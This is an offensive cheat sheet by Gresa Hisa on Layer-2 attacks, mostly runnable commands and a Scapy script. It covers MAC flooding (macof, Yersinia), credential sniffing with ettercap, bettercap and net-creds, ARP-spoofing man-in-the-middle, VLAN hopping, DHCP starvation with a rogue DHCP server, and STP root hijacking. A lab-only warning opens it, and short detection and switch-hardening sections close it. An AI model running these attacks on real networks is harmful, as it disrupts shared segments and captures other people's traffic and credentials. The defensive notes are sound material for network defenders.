# MAC Flooding & Layer-2 Attacks

MAC flooding overwhelms a switch's CAM table (MAC-to-port map) with fake source
MACs. When it fills, many switches "fail open" and flood frames out every port
like a hub — so you can sniff traffic meant for others on the same switch. This
file covers every method and the wider L2 attack set.

**Lab only.** Do this only on a switch you own in an isolated lab. On any network
you don't control it's illegal and disrupts the whole segment.

---

## Basic — the flood

```bash
sudo apt install dsniff -y
sudo macof -i eth0                   # flood with random src MAC + random dst
sudo macof -i eth0 -d 192.168.1.10   # target one destination
```
Stop with `Ctrl+C`, then capture what leaks to your port:

```bash
sudo tcpdump -i eth0 -w leak.pcap
sudo tcpdump -i eth0 'not arp and not broadcast'
```

### Why it works
A switch forwards a frame only out the port where the destination MAC lives
(learned into the limited **CAM table**). Flood it with bogus MACs → real entries
get evicted → frames with "unknown" destinations are flooded out **all** ports.

---

# Advanced

## Method 1 — macof (fast, blunt)

```bash
sudo macof -i eth0 -n 100000         # send a fixed number then stop
# macof fills a typical 8k-16k-entry CAM table in seconds
```

## Method 2 — Yersinia (precise L2 framework)

```bash
sudo yersinia -G                     # GUI: CAM overflow + CDP/DTP/STP/DHCP/802.1Q
sudo yersinia -I                     # ncurses interactive
# CLI example: raw CAM table flooding
sudo yersinia cam -attack 1 -interface eth0
```

## Method 3 — Scapy (full control, custom frames)

```python
# flood.py  —  run: sudo python3 flood.py
from scapy.all import Ether, IP, UDP, RandMAC, RandIP, sendp
pkt = Ether(src=RandMAC(), dst=RandMAC())/IP(src=RandIP(), dst=RandIP())/UDP()
sendp(pkt, iface="eth0", loop=1, inter=0.0001)   # tune inter for rate
```
Scapy lets you shape the frames (valid VLAN tags, specific OUIs) to bypass naive
filters or test a specific switch's learning behaviour.

## Capturing the leak (make the flood useful)

```bash
sudo ettercap -T -i eth0                         # live creds/hosts
sudo bettercap -iface eth0                        # net.sniff on
sudo net-creds -i eth0                            # auto-extract credentials
urlsnarf -i eth0 ; driftnet -i eth0               # URLs / images
tshark -i eth0 -Y 'http.authorization || ftp.request.command=="PASS"'
```

## Targeted MITM is usually better than flooding

MAC flooding is noisy and only works on switches that fail open. For a specific
victim, ARP spoofing gives a clean MITM without blinding the whole switch:

```bash
sudo sysctl -w net.ipv4.ip_forward=1
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 192.168.1.10; arp.spoof on; net.sniff on"
# or
sudo ettercap -T -M arp /192.168.1.10// /192.168.1.1//
```

## VLAN hopping (reach other VLANs)

```bash
# Switch Spoofing — negotiate a trunk via DTP, then you see all VLANs
sudo yersinia dtp -attack 1 -interface eth0
sudo vconfig add eth0 20 ; sudo dhclient eth0.20        # join VLAN 20 once trunked
# Double tagging — one-way into another VLAN (native-VLAN abuse); craft with scapy:
#   Ether()/Dot1Q(vlan=1)/Dot1Q(vlan=20)/IP(dst=victim)/ICMP()
```

## DHCP starvation + rogue DHCP (L2 DoS / MITM)

```bash
sudo yersinia dhcp -attack 1 -interface eth0     # exhaust the DHCP pool
sudo dhcpstarv -i eth0                            # alternative
# then run your own DHCP server handing out your IP as the gateway -> MITM
```

## STP root hijack (become the path everything takes)

```bash
sudo yersinia stp -attack 4 -interface eth0      # claim root bridge -> reroute traffic through you
```

## Detection notes (what defenders see)

- A sudden explosion of distinct source MACs on one port.
- CAM table at capacity; unicast flooding where there shouldn't be any.
- Port-security violation counters / err-disabled ports.

## Defending against L2 attacks (blue team)

```text
Port security      switchport port-security; maximum 2; violation shutdown; mac-address sticky
DHCP snooping      trust only uplink ports -> blocks rogue DHCP + starvation
Dynamic ARP Insp.  drops forged ARP (kills ARP spoofing); depends on DHCP snooping
BPDU Guard         err-disable a port that speaks STP -> stops STP root hijack
DTP off            switchport mode access; switchport nonegotiate -> stops switch spoofing
Native VLAN        set an unused native VLAN, tag it -> stops double-tagging
802.1X             only authenticated devices get a port
Storm control      cap broadcast/unknown-unicast rate per port
```

---

<div align="center">

**Author / Gresa Hisa**

</div>
